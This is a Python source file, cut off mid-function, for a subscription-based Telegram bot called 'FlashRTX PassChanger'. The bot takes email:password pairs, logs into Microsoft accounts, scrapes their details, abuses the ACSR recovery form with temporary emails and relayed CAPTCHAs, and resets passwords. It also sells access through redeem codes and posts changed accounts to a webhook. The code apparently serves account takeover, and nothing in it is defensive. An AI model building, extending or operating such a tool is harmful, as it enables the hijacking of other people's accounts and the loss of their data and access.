import os
import json
import asyncio
import random
import time
import string
import traceback
from datetime import datetime, timedelta
import aiohttp

from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup, BotCommand
from telegram.ext import ApplicationBuilder, CommandHandler, MessageHandler, ContextTypes, filters, CallbackQueryHandler
from telegram.request import HTTPXRequest

# Automation imports
from automation.core import scrape_account_info
from automation.acsr import submit_acsr_form
from automation.acsr_continue import continue_acsr_flow
from automation.reset_password import perform_password_reset
from automation.captcha import download_captcha

# Data manager
CONFIG_FILE = "config.json"
AUTHORIZED_USERS_FILE = "authorized_users.json"
STATS_FILE = "bot_stats.json"
REDEEM_CODES_FILE = "redeem_codes.json"

DATA_DIR = os.path.join(os.path.dirname(os.path.abspath(__file__)), "data")
os.makedirs(DATA_DIR, exist_ok=True)


class BotDataManager:
    def __init__(self):
        self.config = self.load_json(CONFIG_FILE, {"telegram_token": None, "admin_id": None, "webhook_url": None, "bot_enabled": True, "captcha_channel_id": None})
        self.authorized_users = self.load_json(AUTHORIZED_USERS_FILE, {})
        self.redeem_codes = self.load_json(REDEEM_CODES_FILE, {})
        self.processing_sessions = {}
        self.otp_data = {}
        self.stats = self.load_json(STATS_FILE, {"total_processed": 0, "total_success": 0, "total_failed": 0, "users_served": {}})

    def load_json(self, filename, default):
        if os.path.exists(filename):
            try:
                with open(filename, 'r') as f:
                    return json.load(f)
            except:
                pass
        return default

    def save_json(self, filename, data):
        with open(filename, 'w') as f:
            json.dump(data, f, indent=2)

    def save_config(self):
        self.save_json(CONFIG_FILE, self.config)

    def save_authorized_users(self):
        self.save_json(AUTHORIZED_USERS_FILE, self.authorized_users)

    def save_redeem_codes(self):
        self.save_json(REDEEM_CODES_FILE, self.redeem_codes)

    def save_stats(self):
        self.save_json(STATS_FILE, self.stats)

    def is_authorized(self, user_id):
        user_str = str(user_id)
        if user_str not in self.authorized_users:
            return False
        
        meta = self.authorized_users[user_str]
        if not meta.get("authorized"):
            return False
            
        expires_at = meta.get("expires_at")
        if expires_at and expires_at != "lifetime":
            if time.time() > float(expires_at):
                self.revoke_user(user_id)
                return False
        return True

    def authorize_user(self, user_id, by_admin, expires_at=None):
        self.authorized_users[str(user_id)] = {
            "authorized": True, 
            "added_by": str(by_admin), 
            "added_at": str(datetime.now()), 
            "expires_at": str(expires_at) if expires_at else "lifetime", 
            "last_seen": str(datetime.now())
        }
        self.save_authorized_users()

    def revoke_user(self, user_id):
        if str(user_id) in self.authorized_users:
            del self.authorized_users[str(user_id)]
            self.save_authorized_users()

    def create_code(self, duration_days, created_by):
        code = "FLASH-" + "".join(random.choices(string.ascii_uppercase + string.digits, k=10))
        self.redeem_codes[code] = {
            "duration_days": duration_days,
            "created_by": str(created_by),
            "created_at": str(datetime.now())
        }
        self.save_redeem_codes()
        return code

    def use_code(self, user_id, code):
        if code not in self.redeem_codes:
            return False, "Invalid or already redeemed code."
        
        code_data = self.redeem_codes[code]
        duration = code_data["duration_days"]
        
        if duration == "lifetime":
            expires_at = "lifetime"
        else:
            expires_at = time.time() + (int(duration) * 86400)
            
        self.authorize_user(user_id, f"Code:{code}", expires_at)
        del self.redeem_codes[code]
        self.save_redeem_codes()
        return True, duration

    def generate_otp(self, user_id):
        otp = ''.join([str(random.randint(0, 9)) for _ in range(6)])
        self.otp_data[user_id] = {"otp": otp, "expires": datetime.now() + timedelta(minutes=5), "attempts": 0}
        return otp

    def verify_otp(self, user_id, otp):
        if user_id not in self.otp_data:
            return False, "No OTP requested. Use /request_otp first."
        data = self.otp_data[user_id]
        if datetime.now() > data["expires"]:
            del self.otp_data[user_id]
            return False, "OTP expired. Request a new one."
        if data["attempts"] >= 3:
            del self.otp_data[user_id]
            return False, "Maximum attempts exceeded."
        if data["otp"] == otp:
            del self.otp_data[user_id]
            self.processing_sessions[user_id] = {"authenticated": True, "auth_time": datetime.now()}
            return True, "Authentication successful!"
        else:
            data["attempts"] += 1
            return False, f"Invalid OTP. {3 - data['attempts']} attempts remaining."

    def is_authenticated(self, user_id):
        if user_id not in self.processing_sessions:
            return False
        session = self.processing_sessions[user_id]
        auth_time = session.get("auth_time")
        if isinstance(auth_time, str):
            auth_time = datetime.fromisoformat(auth_time)
        if datetime.now() - auth_time > timedelta(hours=24):
            del self.processing_sessions[user_id]
            return False
        return True

    def logout(self, user_id):
        if user_id in self.processing_sessions:
            del self.processing_sessions[user_id]

    def update_stats(self, user_id, success):
        self.stats["total_processed"] += 1
        if success:
            self.stats["total_success"] += 1
        else:
            self.stats["total_failed"] += 1
        user_str = str(user_id)
        if user_str not in self.stats["users_served"]:
            self.stats["users_served"][user_str] = {"processed": 0, "success": 0, "first_seen": str(datetime.now())}
        self.stats["users_served"][user_str]["processed"] += 1
        if success:
            self.stats["users_served"][user_str]["success"] += 1
        self.stats["users_served"][user_str]["last_used"] = str(datetime.now())
        self.save_stats()
    
    def track_user_join(self, user_id):
        user_str = str(user_id)
        if user_str not in self.stats["users_served"]:
            self.stats["users_served"][user_str] = {"processed": 0, "success": 0, "first_seen": str(datetime.now())}
        self.stats["users_served"][user_str]["last_seen"] = str(datetime.now())
        self.save_stats()


data_manager = BotDataManager()

# Emoji & Formatting
EMOJI_SUCCESS = "✅"
EMOJI_ERROR = "❌"
EMOJI_OTP = "🔐"
EMOJI_PROCESS = "🚀"
EMOJI_CAPTCHA = "🖼️"
EMOJI_LOCK = "🔒"
EMOJI_TICK = "✔️"
EMOJI_WARNING = "⚠️"
EMOJI_STATS = "📊"
EMOJI_USERS = "👥"
EMOJI_EMAIL = "📧"
EMOJI_PASSWORD = "🔑"
EMOJI_BROADCAST = "📢"
EMOJI_CHART = "📈"
EMOJI_CLOCK = "⏰"
EMOJI_ROCKET = "🎯"
EMOJI_KEY = "🔑"


def generate_flashrtx_password():
    random_numbers = ''.join([str(random.randint(0, 9)) for _ in range(6)])
    return f"FlashRTX{random_numbers}"


async def send_to_webhook(result):
    webhook_url = data_manager.config.get("webhook_url")
    if not webhook_url:
        return
    webhook_data = {"embeds": [{"title": "Password Changed", "fields": [{"name": "email", "value": result['email']}]}]}
    try:
        async with aiohttp.ClientSession() as session:
            await session.post(webhook_url, json=webhook_data)
    except Exception:
        pass


async def process_account_full(email, password, user_id, chat_id, newpass, app):
    try:
        msg = f"{EMOJI_PROCESS} *Step 1/5: Scraping Account Info*\n\nLogging into `{email}` to gather details..."
        await app.bot.send_message(chat_id=chat_id, text=msg, parse_mode="Markdown")
        loop = asyncio.get_event_loop()
        account_info = await loop.run_in_executor(None, scrape_account_info, email, password)
        if not account_info or account_info.get("error"):
            error_msg = account_info.get('error') if account_info else 'Unknown'
            msg = f"{EMOJI_ERROR} *Login Failed*\n\n{EMOJI_EMAIL} `{email}`\n\nError: {error_msg}"
            await app.bot.send_message(chat_id=chat_id, text=msg, parse_mode="Markdown")
            data_manager.update_stats(user_id, False)
            return
        captcha_image, driver, token, temp_email = await loop.run_in_executor(None, submit_acsr_form, account_info)
        if not captcha_image or not driver:
            msg = f"{EMOJI_ERROR} *ACSR Submission Failed*\n\nCould not submit recovery form for `{email}`"
            await app.bot.send_message(chat_id=chat_id, text=msg, parse_mode="Markdown")
            data_manager.update_stats(user_id, False)
            return
        captcha_filename = os.path.join(DATA_DIR, f"captcha_{user_id}_{int(time.time())}.png")
        captcha_image.seek(0)
        with open(captcha_filename, 'wb') as f:
            f.write(captcha_image.read())
        data_manager.processing_sessions[user_id] = {"driver": driver, "token": token, "temp_email": temp_email, "account_info": account_info, "email": email, "password": password, "desired_password": newpass, "captcha_file": captcha_filename, "captcha_attempts": 0, "chat_id": chat_id, "waiting_for_captcha": True}
        msg = f"{EMOJI_PROCESS} *Step 2/5: Submitting ACSR Form*\n\nAccount info scraped. Generating temp email and submitting recovery form..."
        await app.bot.send_message(chat_id=chat_id, text=msg, parse_mode="Markdown")
        target_chat_id = data_manager.config.get("captcha_channel_id") or chat_id
        with open(captcha_filename, 'rb') as ph:
            caption = f"{EMOJI_CAPTCHA} *CAPTCHA Required (Attempt 1/3)*\n\nReply with the characters you see. Expires in 5 minutes."
            await app.bot.send_photo(chat_id=target_chat_id, photo=ph, caption=caption, parse_mode="Markdown")
        return
    except Exception as e:
        traceback.print_exc()
        msg = f"{EMOJI_ERROR} *Processing Error*\n\n{str(e)}"
        await app.bot.send_message(chat_id=chat_id, text=msg, parse_mode="Markdown")
        data_manager.update_stats(user_id, False)


async def continue_after_captcha_message(user_id, captcha_text, answer_chat_id, app):
    if user_id not in data_manager.processing_sessions:
        await app.bot.send_message(chat_id=answer_chat_id, text=f"{EMOJI_ERROR} *No Active Session*\n\nThere is no process associated with this request.", parse_mode="Markdown")
        return
    session = data_manager.processing_sessions[user_id]
    driver = session["driver"]
    token = session["token"]
    account_info = session["account_info"]
    email = session["email"]
    desired_password = session.get("desired_password")
    original_chat = session.get("chat_id")
    msg = f"{EMOJI_PROCESS} *Step 3/5: CAPTCHA Submission*\n\nProcessing your CAPTCHA answer..."
    await app.bot.send_message(chat_id=original_chat, text=msg, parse_mode="Markdown")
    loop = asyncio.get_event_loop()
    reset_link = await loop.run_in_executor(None, continue_acsr_flow, driver, account_info, token, captcha_text)
    if reset_link == "CAPTCHA_RETRY_NEEDED":
        session["captcha_attempts"] += 1
        if session["captcha_attempts"] >= 3:
            msg = f"{EMOJI_ERROR} *CAPTCHA Failed*\n\n{EMOJI_WARNING} Exceeded maximum retry attempts (3). Process aborted."
            await app.bot.send_message(chat_id=original_chat, text=msg, parse_mode="Markdown")
            driver.quit()
            try:
                os.remove(session.get("captcha_file", ""))
            except:
                pass
            del data_manager.processing_sessions[user_id]
            data_manager.update_stats(user_id, False)
            return
        new_captcha = await loop.run_in_executor(None, download_captcha, driver)
        new_captcha_filename = os.path.join(DATA_DIR, f"captcha_{user_id}_{int(time.time())}.png")
        new_captcha.seek(0)
        with open(new_captcha_filename, 'wb') as f:
            f.write(new_captcha.read())
        if os.path.exists(session.get("captcha_file", "")):
            try:
                os.remove(session.get("captcha_file"))
            except:
                pass
        session["captcha_file"] = new_captcha_filename
        session["waiting_for_captcha"] = True
        with open(new_captcha_filename, 'rb') as ph:
            target = data_manager.config.get("captcha_channel_id") or original_chat
            attempt_num = session["captcha_attempts"] + 1
            caption = f"{EMOJI_CAPTCHA} *CAPTCHA Required (Attempt {attempt_num}/3)*\n\nReply with the characters you see. Expires in 5 minutes."
            await app.bot.send_photo(chat_id=target, photo=ph, caption=caption, parse_mode="Markdown")
        return
    if not reset_link or str(reset_link).startswith("ERROR"):
        msg = f"{EMOJI_ERROR} *ACSR Flow Failed*\n\nError: {reset_link}"
        await app.bot.send_message(chat_id=original_chat, text=msg, parse_mode="Markdown")
        driver.quit()
        try:
            os.remove(session.get("captcha_file", ""))
        except:
            pass
        del data_manager.processing_sessions[user_id]
        data_manager.update_stats(user_id, False)
        return
    msg = f"{EMOJI_PROCESS} *Step 4/5: Password Reset*\n\nResetting password via secure link..."
    await app.bot.send_message(chat_id=original_chat, text=msg, parse_mode="Markdown")
    actual_password = await loop.run_in_executor(None, perform_password_reset, reset_link, email, desired_password)
    if not actual_password:
        msg = f"{EMOJI_ERROR} *Password Reset Failed*\n\nCould not reset password for `{email}`"
        await app.bot.send_message(chat_id=original_chat, text=msg, parse_mode="Markdown")
        driver.quit()
        try:
            os.remove(session.get("captcha_file", ""))
        except:
            pass
        del data_manager.processing_sessions[user_id]
        data_manager.update_stats(user_id, False)
        return
    result = {"email": email, "old_password": session.get("password"), "newpass": actual_password, "user_id": user_id}
    await send_to_webhook(result)
    data_manager.update_stats(user_id, True)
    success_msg = f"""{EMOJI_SUCCESS} *Password Changed Successfully!*

{EMOJI_EMAIL} Email: `{email}`
{EMOJI_PASSWORD} New Password: `{actual_password}`

You can now login with these credentials."""
    await app.bot.send_message(chat_id=original_chat, text=success_msg, parse_mode="Markdown")
    driver.quit()
    try:
        os.remove(session.get("captcha_file", ""))
    except:
        pass
    del data_manager.processing_sessions[user_id]


### Handlers

def is_admin(user_id: int) -> bool:
    env_admin = os.environ.get("ADMIN_IDS")
    if env_admin:
        try:
            return int(env_admin) == int(user_id)
        except:
            return False
    cfg_admin = data_manager.config.get("admin_id")
    if cfg_admin:
        try:
            return int(cfg_admin) == int(user_id)
        except:
            return False
    return False


async def start_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    user_name = update.effective_user.first_name or "User"
    data_manager.track_user_join(user_id)
    
    intro_text = f"""{EMOJI_ROCKET} *Welcome to FlashRTX PassChanger* {EMOJI_ROCKET}

👋 Hello {user_name}! This bot helps you securely change Microsoft account passwords using automated account recovery.

👤 *Owner:* @MR_ZEUS49
💻 *Developer:* @MR_ZEUS49

*Quick Start:*
1️⃣ Use `/redeemcode <code>` if you have a premium voucher key.
2️⃣ Use `/request_otp` to get a one-time password (Authorized users only)
3️⃣ Use `/verify_otp <code>` to authenticate
4️⃣ Use `/process email:password` to start recovery"""
    
    keyboard = [
        [InlineKeyboardButton(f"{EMOJI_PROCESS} Start Process", callback_data="user_start_process"),
         InlineKeyboardButton(f"{EMOJI_CHART} My Stats", callback_data="user_stats")],
        [InlineKeyboardButton(f"{EMOJI_OTP} Request OTP", callback_data="user_request_otp"),
         InlineKeyboardButton(f"{EMOJI_PASSWORD} Status", callback_data="user_status")],
        [InlineKeyboardButton("📖 Help", callback_data="user_help")]
    ]
    
    if is_admin(user_id):
        keyboard.append([InlineKeyboardButton(f"{EMOJI_LOCK} Admin Panel", callback_data="user_admin_panel")])
    
    reply_markup = InlineKeyboardMarkup(keyboard)
    await update.message.reply_text(intro_text, parse_mode="Markdown", reply_markup=reply_markup)


async def help_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    help_text = f"""{EMOJI_LOCK} *FlashRTX PassChanger*
👤 *Owner & Dev:* @MR_ZEUS49

*User Commands:*
{EMOJI_KEY} `/redeemcode <code>` — Redeem a voucher for access
{EMOJI_OTP} `/request_otp` — Get 6-digit code
{EMOJI_TICK} `/verify_otp <code>` — Login with code
{EMOJI_PROCESS} `/process <email:pass> [newpass]` — Start password change
{EMOJI_PASSWORD} `/status` — Check your session
{EMOJI_CHART} `/stats` — View your stats

*Admin Commands:*
{EMOJI_KEY} `/gencode <days/lifetime>` — Create custom access keys
{EMOJI_STATS} `/panel` — Admin control panel
{EMOJI_USERS} `/list_authed` — List authorized users
{EMOJI_USERS} `/users` — Show active users
{EMOJI_BROADCAST} `/broadcast <message>` — Send message to all users
{EMOJI_LOCK} `/auth <id> [mins]` — Authorize user manually
{EMOJI_LOCK} `/unauth <id>` — Revoke user
{EMOJI_LOCK} `/set_webhook <url>` — Set webhook URL
"""
    await update.message.reply_text(help_text, parse_mode="Markdown")


async def gencode_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not is_admin(user_id):
        await update.message.reply_text(f"{EMOJI_ERROR} Access Denied.", parse_mode="Markdown")
        return
        
    if len(context.args) < 1:
        await update.message.reply_text("Usage: `/gencode <days>` or `/gencode lifetime`", parse_mode="Markdown")
        return
        
    duration = context.args[0].strip().lower()
    
    if duration != "lifetime":
        if not duration.isdigit():
            await update.message.reply_text(f"{EMOJI_ERROR} Duration must be a number of days or the word 'lifetime'.", parse_mode="Markdown")
            return
        duration = int(duration)

    new_code = data_manager.create_code(duration, user_id)
    validity_str = "Lifetime Premium" if duration == "lifetime" else f"{duration} Days"
    
    await update.message.reply_text(
        f"{EMOJI_SUCCESS} *New Access Code Generated!*\n\n"
        f"🔑 Code: `{new_code}`\n"
        f"📅 Validity: *{validity_str}*\n\n"
        f"Users can activate this via `/redeemcode {new_code}`", 
        parse_mode="Markdown"
    )


async def redeemcode_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if len(context.args) < 1:
        await update.message.reply_text("Usage: `/redeemcode <your_code>`", parse_mode="Markdown")
        return
        
    code = context.args[0].strip()
    success, result = data_manager.use_code(user_id, code)
    
    if success:
        validity = "Lifetime" if result == "lifetime" else f"{result} days"
        await update.message.reply_text(
            f"{EMOJI_SUCCESS} *Redemption Successful!*\n\n"
            f"You have been granted *{validity}* subscription access to the bot operations.\n"
            f"Use `/request_otp` to begin.", 
            parse_mode="Markdown"
        )
    else:
        await update.message.reply_text(f"{EMOJI_ERROR} *Redemption Failed*\n{result}", parse_mode="Markdown")


async def request_otp(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not data_manager.is_authorized(user_id):
        await update.message.reply_text(f"{EMOJI_ERROR} *Not Authorized / Subscription Expired*\nContact @MR_ZEUS49 or use a voucher code via `/redeemcode`.", parse_mode="Markdown")
        return
    if data_manager.is_authenticated(user_id):
        await update.message.reply_text(f"{EMOJI_TICK} *Already Logged In*\nYou can use `/process` to change passwords.", parse_mode="Markdown")
        return
    otp = data_manager.generate_otp(user_id)
    try:
        otp_msg = f"""{EMOJI_OTP} *Your One-Time Password*

`{otp}`

Expires in: *5 minutes*
Use: `/verify_otp {otp}`"""
        await context.bot.send_message(chat_id=user_id, text=otp_msg, parse_mode="Markdown")
        await update.message.reply_text(f"{EMOJI_SUCCESS} OTP sent to your private chat.", parse_mode="Markdown")
    except Exception:
        await update.message.reply_text(f"{EMOJI_ERROR} Failed to send OTP. Start a private chat with the bot first.", parse_mode="Markdown")


async def verify_otp_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if len(context.args) < 1:
        await update.message.reply_text("Usage: `/verify_otp <6-digit code>`", parse_mode="Markdown")
        return
    code = context.args[0].strip()
    success, message = data_manager.verify_otp(user_id, code)
    if success:
        await update.message.reply_text(f"{EMOJI_SUCCESS} *Authentication Success*\n\n{message}\nYou can now use `/process` to change passwords!", parse_mode="Markdown")
    else:
        await update.message.reply_text(f"{EMOJI_ERROR} *Authentication Failed*\n\n{message}", parse_mode="Markdown")


async def process_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not data_manager.is_authenticated(user_id):
        await update.message.reply_text(f"{EMOJI_ERROR} *Not Logged In*\nUse `/request_otp` and `/verify_otp` first.", parse_mode="Markdown")
        return
    if len(context.args) < 1:
        await update.message.reply_text("Usage: `/process <email:pass> [newpass]`", parse_mode="Markdown")
        return
    emailpass = context.args[0]
    newpass = context.args[1] if len(context.args) > 1 else None
    if ":" not in emailpass:
        await update.message.reply_text(f"{EMOJI_ERROR} Invalid format. Use `email:password`", parse_mode="Markdown")
        return
    email, password = emailpass.split(":", 1)
    final_newpass = newpass if newpass and len(newpass) > 8 else generate_flashrtx_password()
    msg = f"""{EMOJI_PROCESS} *Starting Process*

{EMOJI_EMAIL} *Email:* `{email}`
{EMOJI_PASSWORD} *Target Password:* `{final_newpass}`

Updates will follow shortly..."""
    await update.message.reply_text(msg, parse_mode="Markdown")
    asyncio.create_task(process_account_full(email.strip(), password.strip(), user_id, update.effective_chat.id, final_newpass, context.application))


async def status_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not data_manager.is_authenticated(user_id):
        await update.message.reply_text(f"{EMOJI_ERROR} *Not Logged In*\nUse `/request_otp` first.", parse_mode="Markdown")
        return
    if user_id in data_manager.processing_sessions:
        s = data_manager.processing_sessions[user_id]
        msg = f"""{EMOJI_CAPTCHA} *Active Session*

{EMOJI_EMAIL} *Email:* `{s.get('email')}`
{EMOJI_CAPTCHA} *CAPTCHA Attempts:* {s.get('captcha_attempts')}/3

Waiting for CAPTCHA solution..."""
        await update.message.reply_text(msg, parse_mode="Markdown")
    else:
        await update.message.reply_text(f"{EMOJI_TICK} *Ready*\nNo active process. Use `/process` to start.", parse_mode="Markdown")


async def text_message_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    msg = update.message
    user_id = msg.from_user.id
    
    if not msg or not msg.text:
        return
    
    admin_action = context.user_data.get('admin_action')
    if admin_action == 'auth_prompt':
        try:
            target_id = int(msg.text.strip())
            data_manager.authorize_user(target_id, user_id)
            await msg.reply_text(f"{EMOJI_SUCCESS} *User Authorized*\n\nUser: `{target_id}`", parse_mode="Markdown")
        except Exception as e:
            await msg.reply_text(f"{EMOJI_ERROR} Invalid input: {e}", parse_mode="Markdown")
        context.user_data.pop('admin_action', None)
        return
    
    elif admin_action == 'unauth_prompt':
        try:
            target_id = int(msg.text.strip())
            data_manager.revoke_user(target_id)
            await msg.reply_text(f"{EMOJI_LOCK} *User Revoked*\n\nUser: `{target_id}`", parse_mode="Markdown")
        except Exception as e:
            await msg.reply_text(f"{EMOJI_ERROR} Invalid input: {e}", parse_mode="Markdown")
        context.user_data.pop('admin_action', None)
        return
    
    elif admin_action == 'broadcast_prompt':
        message = msg.text.strip()
        bc_text = f"{EMOJI_BROADCAST} *Admin Broadcast from @MR_ZEUS49:*\n\n{message}"
        success_count = 0
        fail_count = 0
        
        for uid in data_manager.authorized_users:
            try:
                await context.bot.send_message(chat_id=int(uid), text=bc_text, parse_mode="Markdown")
                success_count += 1
            except Exception as e:
                fail_count += 1
                print(f"Failed to send to {uid}: {e}")
        
        result_text = f"""{EMOJI_SUCCESS} *Broadcast Complete*

{EMOJI_TICK} Delivered: *{success_count}*
{EMOJI_ERROR} Failed: *{fail_count}*
{EMOJI_USERS} Total: *{success_count + fail_count}*
"""
        await msg.reply_text(result_text, parse_mode="Markdown")
        context.user_data.pop('admin_action', None)
        return
    
    pending_action = context.user_data.get('pending_action')
    if pending_action == 'process_input':
        if not data_manager.is_authenticated(user_id):
            await msg.reply_text(f"{EMOJI_ERROR} *Not Authenticated*\n\nUse `/request_otp` first.", parse_mode="Markdown")
            context.user_data.pop('pending_action', None)
            return
        
        emailpass = msg.text.strip()
        if ":" not in emailpass:
            await msg.reply_text(f"{EMOJI_ERROR} Invalid format. Use `email:password`", parse_mode="Markdown")
            return
        
        parts = emailpass.split(":")
        email = parts[0]
        password = parts[1]
        newpass = parts[2] if len(parts) > 2 else None
        final_newpass = newpass if newpass and len(newpass) > 8 else generate_flashrtx_password()
        
        msg_text = f"""{EMOJI_PROCESS} *Starting Process*

{EMOJI_EMAIL} *Email:* `{email}`
{EMOJI_PASSWORD} *Target Password:* `{final_newpass}`

Updates will follow shortly..."""
        await msg.reply_text(msg_text, parse_mode="Markdown")
        asyncio.create_task(process_account_full(email.strip(), password.strip(), user_id, msg.chat_id, final_newpass, context.application))
        context.user_data.pop('pending_action', None)
        return
    
    for uid, session in list(data_manager.processing_sessions.items()):
        if session.get("waiting_for_captcha"):
            target_channel = data_manager.config.get("captcha_channel_id")
            if target_channel and int(target_channel) != msg.chat_id:
                continue
            session["waiting_for_captcha"] = False
            await update.message.reply_text(f"{EMOJI_PROCESS} *Processing CAPTCHA answer...*", parse_mode="Markdown")
            await continue_after_captcha_message(int(uid), msg.text.strip(), msg.chat_id, context.application)
            return


async def panel_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not is_admin(user_id):
        await update.message.reply_text(f"{EMOJI_ERROR} Access Denied", parse_mode="Markdown")
        return
    
    stats = data_manager.stats
    total_users = len(data_manager.authorized_users)
    active_auths = sum(1 for u in data_manager.authorized_users.values() if u.get('authorized'))
    processing = len(data_manager.processing_sessions)
    success_rate = (stats.get('total_success') / max(stats.get('total_processed'), 1)) * 100
    
    panel_text = f"""{EMOJI_STATS} *Admin Control Panel*
Owner & Developer: @MR_ZEUS49

{EMOJI_USERS} *Users:*
  • Total Authorized: *{active_auths}*
  • Total Registered: *{total_users}*
  • Currently Processing: *{processing}*

{EMOJI_CHART} *Statistics:*
  • Total Processed: *{stats.get('total_processed')}*
  • ✅ Successful: *{stats.get('total_success')}*
  • ❌ Failed: *{stats.get('total_failed')}*
  • Success Rate: *{success_rate:.1f}%*

*Select an option:*"""
    
    keyboard = [
        [InlineKeyboardButton(f"{EMOJI_USERS} List Users", callback_data="admin_list_users"),
         InlineKeyboardButton(f"{EMOJI_STATS} View Stats", callback_data="admin_stats")],
        [InlineKeyboardButton(f"{EMOJI_LOCK} Authorize User", callback_data="admin_auth_prompt"),
         InlineKeyboardButton(f"{EMOJI_LOCK} Revoke User", callback_data="admin_unauth_prompt")],
        [InlineKeyboardButton(f"{EMOJI_BROADCAST} Broadcast", callback_data="admin_broadcast_prompt")],
        [InlineKeyboardButton(f"{EMOJI_CHART} Banned List", callback_data="admin_banned_list"),
         InlineKeyboardButton("🔄 Refresh", callback_data="admin_refresh_panel")]
    ]
    
    reply_markup = InlineKeyboardMarkup(keyboard)
    await update.message.reply_text(panel_text, parse_mode="Markdown", reply_markup=reply_markup)


async def callback_query_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    user_id = query.from_user.id
    
    if query.data == "user_stats":
        await query.answer()
        await stats_handler(update, context)
    
    elif query.data == "user_request_otp":
        await query.answer()
        await request_otp(update, context)
    
    elif query.data == "user_status":
        await query.answer()
        await status_handler(update, context)
    
    elif query.data == "user_help":
        await query.answer()
        await help_handler(update, context)
    
    elif query.data == "user_start_process":
        await query.answer()
        await query.edit_message_text(
            f"{EMOJI_PROCESS} *Start Password Recovery*\n\n"
            f"Please send your credentials in this format:\n"
            f"`email@example.com:YourPassword`\n\n"
            f"Optional: Add custom password:\n"
            f"`email@example.com:YourPassword NewPassword123`",
            parse_mode="Markdown"
        )
        context.user_data['pending_action'] = 'process_input'
    
    elif query.data == "user_admin_panel":
        if not is_admin(user_id):
            await query.answer(f"{EMOJI_ERROR} Access Denied", show_alert=True)
            return
        await query.answer()
        await panel_handler(update, context)
    
    elif query.data == "admin_list_users":
        if not is_admin(user_id):
            await query.answer(f"{EMOJI_ERROR} Access Denied", show_alert=True)
            return
        await query.answer()
        await users_handler(update, context)
    
    elif query.data == "admin_stats":
        if not is_admin(user_id):
            await query.answer(f"{EMOJI_ERROR} Access Denied", show_alert=True)
            return
        await query.answer()
        await stats_handler(update, context)
    
    elif query.data == "admin_auth_prompt":
        if not is_admin(user_id):
            await query.answer(f"{EMOJI_ERROR} Access Denied", show_alert=True)
            return
        await query.answer()
        await query.edit_message_text(f"{EMOJI_LOCK} *Authorize User*\n\nReply with user ID:", parse_mode="Markdown")
        context.user_data['admin_action'] = 'auth_prompt'
    
    elif query.data == "admin_unauth_prompt":
        if not is_admin(user_id):
            await query.answer(f"{EMOJI_ERROR} Access Denied", show_alert=True)
            return
        await query.answer()
        await query.edit_message_text(f"{EMOJI_LOCK} *Revoke User*\n\nReply with user ID:", parse_mode="Markdown")
        context.user_data['admin_action'] = 'unauth_prompt'
    
    elif query.data == "admin_broadcast_prompt":
        if not is_admin(user_id):
            await query.answer(f"{EMOJI_ERROR} Access Denied", show_alert=True)
            return
        await query.answer()
        await query.edit_message_text(f"{EMOJI_BROADCAST} *Broadcast Message*\n\nReply with your message:", parse_mode="Markdown")
        context.user_data['admin_action'] = 'broadcast_prompt'
    
    elif query.data == "admin_banned_list":
        if not is_admin(user_id):
            await query.answer(f"{EMOJI_ERROR} Access Denied", show_alert=True)
            return
        await query.answer()
        await query.edit_message_text(f"{EMOJI_LOCK} *Banned Users*\n\nNo banned users yet.", parse_mode="Markdown")
    
    elif query.data == "admin_refresh_panel":
        if not is_admin(user_id):
            await query.answer(f"{EMOJI_ERROR} Access Denied", show_alert=True)
            return
        await query.answer()
        await panel_handler(update, context)


async def auth_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not is_admin(user_id):
        await update.message.reply_text(f"{EMOJI_ERROR} Access Denied", parse_mode="Markdown")
        return
    if len(context.args) < 1:
        await update.message.reply_text("Usage: `/auth <telegram_user_id> [duration_minutes]`", parse_mode="Markdown")
        return
    target = context.args[0]
    duration = int(context.args[1]) if len(context.args) > 1 else None
    try:
        target_id = int(target)
    except:
        await update.message.reply_text(f"{EMOJI_ERROR} Invalid user ID", parse_mode="Markdown")
        return
    expires_at = None
    duration_text = "permanent"
    if duration:
        expires_at = time.time() + (duration * 60)
        duration_text = f"{duration} minutes"
    data_manager.authorize_user(target_id, user_id, expires_at)
    await update.message.reply_text(f"{EMOJI_SUCCESS} *Authorized*\n\nUser: `{target_id}`\nDuration: *{duration_text}*", parse_mode="Markdown")


async def unauth_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not is_admin(user_id):
        await update.message.reply_text(f"{EMOJI_ERROR} Access Denied", parse_mode="Markdown")
        return
    if len(context.args) < 1:
        await update.message.reply_text("Usage: `/unauth <telegram_user_id>`", parse_mode="Markdown")
        return
    try:
        target_id = int(context.args[0])
    except:
        await update.message.reply_text(f"{EMOJI_ERROR} Invalid user ID", parse_mode="Markdown")
        return
    data_manager.revoke_user(target_id)
    await update.message.reply_text(f"{EMOJI_LOCK} *User Revoked*\n\nUser: `{target_id}` access removed.", parse_mode="Markdown")


async def list_authed_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not is_admin(user_id):
        await update.message.reply_text(f"{EMOJI_ERROR} Access Denied", parse_mode="Markdown")
        return
    lines = [f"{EMOJI_USERS} *Authorized Users*\n"]
    for uid, meta in data_manager.authorized_users.items():
        expires = meta.get('expires_at', 'lifetime')
        if expires != 'lifetime' and time.time() > float(expires):
            continue
        status = EMOJI_SUCCESS if meta.get('authorized') else EMOJI_ERROR
        lines.append(f"{status} `{uid}` (Expires: {expires if expires == 'lifetime' else datetime.fromtimestamp(float(expires)).strftime('%Y-%m-%d')})")
    text = "\n".join(lines) if len(lines) > 1 else f"{EMOJI_USERS} *Authorized Users*\n\nNo users authorized yet."
    await update.message.reply_text(text, parse_mode="Markdown")


async def users_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not is_admin(user_id):
